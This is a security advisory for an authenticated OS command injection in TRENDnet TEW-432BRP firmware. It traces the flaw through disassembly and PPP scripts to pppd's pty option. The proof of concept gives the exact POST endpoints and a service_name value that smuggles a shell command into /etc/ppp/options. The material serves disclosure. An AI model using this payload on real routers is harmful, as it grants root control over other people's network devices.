# Authenticated OS Command Injection via Unvalidated PPPoE `service_name` / L2TP `user_name` Stored in MIB and Written to `/etc/ppp/options`

> **Status:** CVE: Not assigned (identifier requested). Vendor notified. Repository published for coordinated disclosure.

## Summary

A second-order OS command injection vulnerability was discovered in TRENDnet
TEW-432BRP D1.2R firmware FW3.10B20. The web handler `SetWANPPPoE_Handler` in
`/bin/boa` stores the caller-supplied PPPoE `service_name` into MIB id 261
(and 419 on the RU path) without any character or length filtering, and the
root-owned script `/bin/pppoe.sh` later reads that value back and writes it
unescaped into `/etc/ppp/options`. `pppd`, which the same script starts as
root, interprets an injected `pty` option by executing its argument through
`/bin/sh -c`. An attacker who can authenticate to the web interface (the device
ships with a well-known default administrator credential) can therefore execute
arbitrary commands as root. The same pattern exists on four configuration paths
(MIB 261, 334, 419 and 449: PPPoE service name, L2TP user name, and their RU
variants).

## Affected Product

- Vendor: TRENDnet
- Product: TEW-432BRP (hardware revision D1.2R)
- Firmware: FW3.10B20
- SHA-256 of the tested image:
  `95d874ce56e2c4257f9006670237618f5036973ba27c11ad0b6e06a152028a78`
- Platform: MIPS32 big-endian, uClibc (`/lib/ld-uClibc.so.0`), BusyBox v1.00-pre8

## Vulnerability Details

- Type: OS Command Injection (CWE-78) — second order, config-value to root script
- Component: `/bin/boa` (web server) + `/bin/pppoe.sh`, `/bin/pppoe_ru.sh`,
  `/bin/l2tp.sh`, `/bin/l2tp_ru.sh` + `/bin/pppd`
- Entry points: `POST /goform/formSetWanPPPoE`, `POST /goform/formSetWanPPPoE_RU`,
  `POST /goform/formSetWanL2TP`, `POST /goform/formSetWanL2TP_RU`; the stored value is
  later used when the WAN connection is brought up (`formSetWanStatus` / connect=1).

### 1. Input path in `/bin/boa`

`SetWANPPPoE_Handler` (dynamic symbol at `0x0043a3cc`, called from
`formSetWanPPPoE` @ `0x0043b8b4` at `0x0043b93c` and from `formSetWanPPPoE_RU`
@ `0x0043a0c4` at `0x0043a14c`):

```
0x0043a4d8  addiu a1, a1, 0x7248                ; "service_name"
0x0043a4ec  lw    t9, websGetVar
0x0043a4fc  move  a1, v0                        ; a1 = service_name
0x0043a500  beqz  s3, 0x43a50c                  ; RU flag
0x0043a504  addiu s1, zero, 0x105               ; MIB 261 (0x105)
0x0043a508  addiu s1, zero, 0x1a3               ; MIB 419 (0x1a3)
0x0043a50c  lb    v0, (a1)
0x0043a510  bnez  v0, 0x43b564                  ; non-empty -> apmib_set
...
0x0043b564  move  a0, s1                        ; MIB id
0x0043b568  lw    t9, apmib_set
0x0043b56c  jalr  t9                            ; apmib_set(261|419, service_name)
```

No character or length check is applied to `service_name` before `apmib_set`.

`SetWANL2TP_Handler` (dynamic symbol at `0x0043d7c8`) follows the same pattern
for `user_name`:

```
0x0043d8d8  addiu a1, a1, 0x7258                ; "user_name"
0x0043d8ec  lw    t9, websGetVar
0x0043d904  addiu s1, zero, 0x14e               ; MIB 334 (0x14e)
0x0043d908  addiu s1, zero, 0x1c1               ; MIB 449 (0x1c1)
...
0x0043e8cc  lw    t9, apmib_set                 ; apmib_set(334|449, user_name)
```

### 2. MIB id → name mapping (from `/lib/apmib.so` descriptor table)

The MIB descriptor table in `/lib/apmib.so` (table at vaddr `0x47110`, 0x30-byte
entries: `u32 id; char name[32]; u32 type; u32 offset; u32 size;`) gives:

| MIB id | Name | Size | Set by |
|---|---|---|---|
| 261 (`0x105`) | `PPP_SERVICE_NAME` | 64 | `SetWANPPPoE_Handler` (service_name) |
| 334 (`0x14e`) | `L2TP_USER_NAME` | 72 | `SetWANL2TP_Handler` (user_name) |
| 419 (`0x1a3`) | `PPPOE_RU_SERVICE_NAME` | 64 | `SetWANPPPoE_Handler` (RU) |
| 449 (`0x1c1`) | `L2TP_RU_USER_NAME` | 72 | `SetWANL2TP_Handler` (RU) |

### 3. Sink: root scripts → `/etc/ppp/options` → `pppd`

`/bin/pppoe.sh` (root-owned, started by boa, `boa.conf`: `User root`):

```
15: eval `flash get PPP_USER_NAME`        # MIB 261 = PPP_SERVICE_NAME at line 24
24: eval `flash get PPP_SERVICE_NAME`
76: if [ -n "$PPP_SERVICE_NAME" ]; then
77:   echo "plugin /etc/ppp/plugins/libplugin.a rp_pppoe_service \"$PPP_SERVICE_NAME\" $WAN" >> $OPTIONS
...
146: pppd
```

A value such as `x" pty "/bin/echo RCE-AS-ROOT > /tmp/f3_rce_root" #` turns that
options line into:

```
plugin /etc/ppp/plugins/libplugin.a rp_pppoe_service "x" pty "/bin/echo RCE-AS-ROOT > /tmp/f3_rce_root" #" eth1
```

`pppd` (MIPS, `/bin/pppd`) defines the `pty` option ("Script to run on pseudo-tty
master ...", string at file offset `0x3d434`, global `ptycommand` at `0x472a`) and
executes its argument through `/bin/sh -c` (strings `/bin/sh`, `sh`, `-c` adjacent at
file offset `0x37c58`).

The other three paths use the same sink:

- `/bin/pppoe_ru.sh` line 79: `... rp_pppoe_service \"$PPPOE_RU_SERVICE_NAME\" $WAN` (MIB 419)
- `/bin/l2tp.sh` line 122: `echo "name $L2TP_USER_NAME" >> $OPTIONS` (MIB 334; unquoted)
- `/bin/l2tp_ru.sh` line 124: `echo "name $L2TP_RU_USER_NAME" >> $OPTIONS` (MIB 449; unquoted)
  (`l2tpd` is then started with `pppoptfile = /etc/ppp/options`, line 142)

## Proof of Concept (researcher's rehost test record)

1. Authenticate to the web interface.
2. POST to `/goform/formSetWanPPPoE` with
   `service_name = x" pty "/bin/echo RCE-AS-ROOT > /tmp/f3_rce_root" #`
3. POST `connect=1` to `/goform/formSetWanStatus`.
4. `/tmp/f3_rce_root` is created, owned by root.

All four paths (MIB 261, 334, 419, 449) were reproduced end-to-end.

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H  (8.0)
```

## Discovery

Discovered by Zimo-666 via firmware reverse engineering and dynamic verification.

---

## Repository files

| File | Content |
|---|---|
| `README.md` | This advisory |
| `evidence/FW_static_boa_pppoe.txt` | Annotated disassembly of `SetWANPPPoE_Handler` / `SetWANL2TP_Handler` and MIB writes |
| `evidence/FW_static_mib_table.txt` | `/lib/apmib.so` MIB descriptor table entries for ids 261/334/419/449 |
| `evidence/FW_static_scripts.txt` | `/etc/profile`, `boa.conf`, `pppoe.sh`, `pppoe_ru.sh`, `l2tp.sh`, `l2tp_ru.sh` excerpts |
| `evidence/FW_static_pppd_pty.txt` | `/bin/pppd` `pty` option / `/bin/sh -c` strings |
